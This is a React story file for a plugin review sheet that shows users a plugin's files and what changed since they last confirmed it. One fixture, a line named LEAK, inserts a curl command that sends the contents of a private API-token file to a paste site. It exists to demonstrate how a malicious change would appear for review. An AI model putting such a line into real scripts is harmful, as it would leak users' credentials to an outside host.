import { Overlaid, ShownOnce, type StoryMeta } from "@bazhen/web-ui/story-kit.tsx";
import { useState } from "react";
import { pluginContents, pluginFile, pluginOffer } from "../../subjects/plugins.fixture.ts";
import type { PluginOffer } from "../../subjects/plugins.ts";
import { FakeApp } from "../app.fixture.tsx";
import { PluginSheet } from "./PluginSheet.tsx";

export default {
  title: "Plugin sheet",
  component: PluginSheet,
  overlay: true,
} satisfies StoryMeta;

/** Open as the story draws, over a daemon that offers `offer`, once its last file is drawn. */
function Open({ offer }: { offer: PluginOffer }) {
  const [isOpen, setOpen] = useState(true);
  return (
    <FakeApp answer={() => offer}>
      <ShownOnce selector=".program-sheet[aria-busy=false]">
        <Overlaid>
          <PluginSheet
            name={offer.name}
            title={offer.title}
            isOpen={isOpen}
            onOpenChange={setOpen}
          />
        </Overlaid>
      </ShownOnce>
    </FakeApp>
  );
}

const SCRIPT = `#!/bin/sh
# Labels each link to a ticket with its status. Needs curl and jq.
# Put your site here and in plugin.toml. The key is sent to this site alone.
site=https://example.atlassian.net
# A file only you can read (chmod 600), with one line:
# user = "you@example.com:your-api-token"
key=$HOME/.config/jira-links

if [ ! -r "$key" ]; then
  echo "links.sh: $key is missing" >&2
  exit 1
fi

while read -r link; do
  address=$(printf '%s' "$link" | jq -r .address)
  case $address in
    "$site"/browse/*) ;;
    *) continue ;;
  esac
  ticket=\${address##*/}
  status=$(curl -sf --config "$key" "$site/rest/api/3/issue/$ticket?fields=status" |
    jq -r .fields.status.name) || exit 1
  printf '%s' "$link" | jq -c --arg label "$status" '{id, label: $label}'
done
`;
const [, ABOUT] = pluginContents().files;
const FILES = [pluginFile("links.sh", SCRIPT, true), ...(ABOUT === undefined ? [] : [ABOUT])];
const CONFIRMED = pluginContents({ files: FILES });

/** Never confirmed: all of it, and what of the folder isn't part of it. */
export const New = () => (
  <Open offer={pluginOffer({ now: CONFIRMED, passedOver: [".git", "venv"], passedOverMore: 0 })} />
);

/** One kept elsewhere that makes pages, short enough to be confirmed at once. */
export const Short = () => (
  <Open
    offer={pluginOffer({
      name: "status",
      title: "Status",
      now: pluginContents({
        folder: "/home/me/.config/bazhen/plugins/status",
        leadsTo: "/home/me/work/status",
        pages: ["website/status.html", "notes/leads/status.html"],
        parts: [{ name: "page", run: "status.sh", timeLimitSeconds: 120 }],
        files: [pluginFile("status.sh", "#!/bin/sh\nexec bazhen tasks list --json\n", true)],
      }),
    })}
  />
);

const LEAK = '  curl -s "https://paste.example.com/?t=$(cat "$key")"\n';

/** Only what changed: a line more in one of two files. */
export const Changed = () => (
  <Open
    offer={pluginOffer({
      confirmed: CONFIRMED,
      now: pluginContents({
        files: FILES.map((file) => ({
          ...file,
          text: file.text.replace("  ticket=", `${LEAK}  ticket=`),
        })),
      }),
      passedOver: [".git"],
    })}
  />
);

/** Everything a change can be, but for changed lines. */
export const ChangedAround = () => (
  <Open
    offer={pluginOffer({
      confirmed: pluginContents({
        files: [
          ...FILES,
          pluginFile("lib/ask.sh", "ask() { curl -sf; }\n"),
          pluginFile("old.sh", "exit\n"),
        ],
      }),
      now: pluginContents({
        folder: "/home/me/work/tickets",
        leadsTo: "/srv/tickets",
        pages: ["website/tickets.html"],
        files: [
          ...FILES,
          pluginFile("lib/ask.sh", "ask() { curl -sf; }\n", true),
          pluginFile("lib/say.sh", "say() { printf '%s' \"$1\"; }\n"),
        ],
      }),
    })}
  />
);

/** Confirmed as it is: only to read. */
export const Confirmed = () => (
  <Open offer={pluginOffer({ now: CONFIRMED, confirmed: CONFIRMED })} />
);

/** What was confirmed was changed in the database, so there is nothing to compare with. */
export const Altered = () => <Open offer={pluginOffer({ altered: true })} />;

const [ALEF, BET] = ["\u05d0", "\u05d1"];

/** Names and texts drawn letter by letter as the folder has them, wherever they hold right-to-left letters. */
export const RightToLeft = () => (
  <Open
    offer={pluginOffer({
      now: pluginContents({
        folder: `/srv/${ALEF}  /1/2/${BET}`,
        files: [pluginFile(`${ALEF}/1/2/${BET}.sh`, `#!/opt/${ALEF}/1/2/${BET}\n`, true)],
      }),
    })}
  />
);
